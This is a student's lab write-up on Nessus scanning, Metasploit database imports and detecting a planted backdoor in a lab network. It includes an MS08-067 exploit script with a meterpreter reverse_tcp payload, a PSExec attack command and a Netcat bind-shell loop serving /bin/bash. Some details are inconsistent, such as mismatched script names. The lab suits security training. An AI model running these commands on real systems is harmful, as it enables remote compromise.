# Lab 8 – : Nessus Scanning, Metasploit DB Integration & Backdoor Detection

## Objective
Run vulnerability scans with Nessus, import results into the Metasploit database, query hosts/services/vulnerabilities, deploy a custom Netcat backdoor, and use Nessus + Metasploit together to detect the planted backdoor.

## 1. Starting Nessus and Running a Basic Scan
```bash
service nessusd start
firefox https://localhost:8834 &
```
- Selected **Basic Network Scan**.
- Entered the target IPs (Windows XP, Ubuntu, etc.) and clicked **Launch**.
- Once complete (green check mark), opened the scan report and exported it — saved automatically to `Downloads` as a `.nessus` file.

![Step 1](screenshots/step01.png)
![Step 2](screenshots/step02.png)
![Step 3](screenshots/step03.png)
![Step 4](screenshots/step04.png)
![Step 5](screenshots/step05.png)
![Step 6](screenshots/step06.png)

## 2. Setting Up the Metasploit Database
```bash
service postgresql restart
msfconsole
msf > db_status
msfdb delete
msfdb init
cp /usr/share/metasploit-framework/config/database.yml /root/.msf4/
service postgresql restart
msfconsole
msf > db_status
msf > hosts
```

![Step 7](screenshots/step07.png)
![Step 8](screenshots/step08.png)
![Step 9](screenshots/step09.png)
![Step 10](screenshots/step10.png)

## 3. Nmap Scans Imported into Metasploit
```
msf > db_nmap -n -sT -O <Ubuntu_IP>
msf > hosts
msf > services
```
```bash
nmap -n -sT -O <WindowsXP_IP> -oX /tmp/test.xml
```
```
msf > db_import /tmp/test.xml
```

![Step 11](screenshots/step11.png)
![Step 12](screenshots/step12.png)
![Step 13](screenshots/step13.png)
![Step 14](screenshots/step14.png)

## 4. Importing Nessus Results & Querying Vulnerabilities
```
msf > db_import /home/kali/Downloads/Test_Scan_jh5h92.nessus
msf > vulns
msf > hosts -S linux
msf > vulns -p 445
msf > vulns -S rpc
```

![Step 15](screenshots/step15.png)
![Step 16](screenshots/step16.png)
![Step 17](screenshots/step17.png)
![Step 18](screenshots/step18.png)
![Step 19](screenshots/step19.png)

## 5. Cleaning Up the Database
```
msf > hosts --delete 192.168.159.*
msf > db_disconnect
msf > exit
```

![Step 20](screenshots/step20.png)

## 6. Automated Exploit Script
Created a reusable shell script for the MS08-067 SMB exploit:

```bash
cd /tmp
su kali
sudo gedit test.sh
```
```bash
#!/bin/bash
msfconsole -x "use exploit/windows/smb/ms08_067_netapi; set RHOST $1; \
set PAYLOAD windows/meterpreter/reverse_tcp; set LHOST $2; exploit -j"
```
```bash
chmod 744 test.sh
./test.sh 192.168.159.129 192.168.159.128
```

![Step 21](screenshots/step21.png)
![Step 22](screenshots/step22.png)
![Step 23](screenshots/step23.png)
![Step 24](screenshots/step24.png)
![Step 25](screenshots/step25.png)

## Question 1 — Starting Nessus
Nessus is started the same way PostgreSQL is started for Metasploit:
```bash
service postgresql start
sudo systemctl start postgresql
```

## Question 2 — MAC Address Reconnaissance
In Metasploit, gathering a host's **MAC address** during reconnaissance helps identify devices uniquely and reveals manufacturer information (useful for device fingerprinting). This supports network mapping — an attacker could spoof a legitimate MAC address to gain access — and is commonly used in penetration testing to plan further exploitation and fingerprint network assets.

## 7. PSExec Automation Script
```bash
cd /tmp
nano psexec_metas.sh
chmod +x psexec_metas.sh
./psexec_attack.sh 192.168.159.131 password 192.168.159.128
```

![Step 26](screenshots/step26.png)
![Step 27](screenshots/step27.png)
![Step 28](screenshots/step28.png)
![Step 29](screenshots/step29.png)
![Step 30](screenshots/step30.png)

## 8. Planting a Netcat Backdoor (Ubuntu)
```bash
# As root on Ubuntu
while (true); do echo "started"; nc -lnvp 3333 -e /bin/bash; done
```

![Step 31](screenshots/step31.png)
![Step 32](screenshots/step32.png)

## 9. Detecting the Backdoor with Nessus + Metasploit
- In Nessus: **New Scan → Advanced Scan**, entered the Ubuntu IP as the target, clicked **Launch**.
- Saved the results and renamed the export to `ubuntu_backdoor.nessus`.
- Back in Kali, ran a Metasploit Nmap scan and imported both the Nmap and Nessus results:

```
msf > db_nmap -n -sT 192.168.159.130
msf > hosts
msf > services
msf > db_import /tmp/test.xml
msf > db_import /home/kali/Downloads/ubuntu_backdoor.nessus
msf > vulns
msf > vulns -p 3333
```

**Result:** Nessus identified the open port 3333 as a vulnerability — confirming Nessus successfully detected the planted backdoor.

![Step 33](screenshots/step33.png)
![Step 34](screenshots/step34.png)
![Step 35](screenshots/step35.png)
![Step 36](screenshots/step36.png)
![Step 37](screenshots/step37.png)
![Step 38](screenshots/step38.png)
![Step 39](screenshots/step39.png)
![Step 40](screenshots/step40.png)
![Step 41](screenshots/step41.png)
![Step 42](screenshots/step42.png)
![Step 43](screenshots/step43.png)
![Step 44](screenshots/step44.png)
![Step 45](screenshots/step45.png)
![Step 46](screenshots/step46.png)
![Step 47](screenshots/step47.png)
![Step 48](screenshots/step48.png)

## Key Takeaways
- Nessus and Metasploit's database integrate well: Nmap and Nessus scan results can be imported and cross-referenced for host/vulnerability/service data.
- Targeted vulnerability queries (`vulns -p`, `vulns -S`) make large scan datasets actionable.
- A vulnerability scanner can detect unauthorized open ports/backdoors — useful both offensively (verification) and defensively (detection).
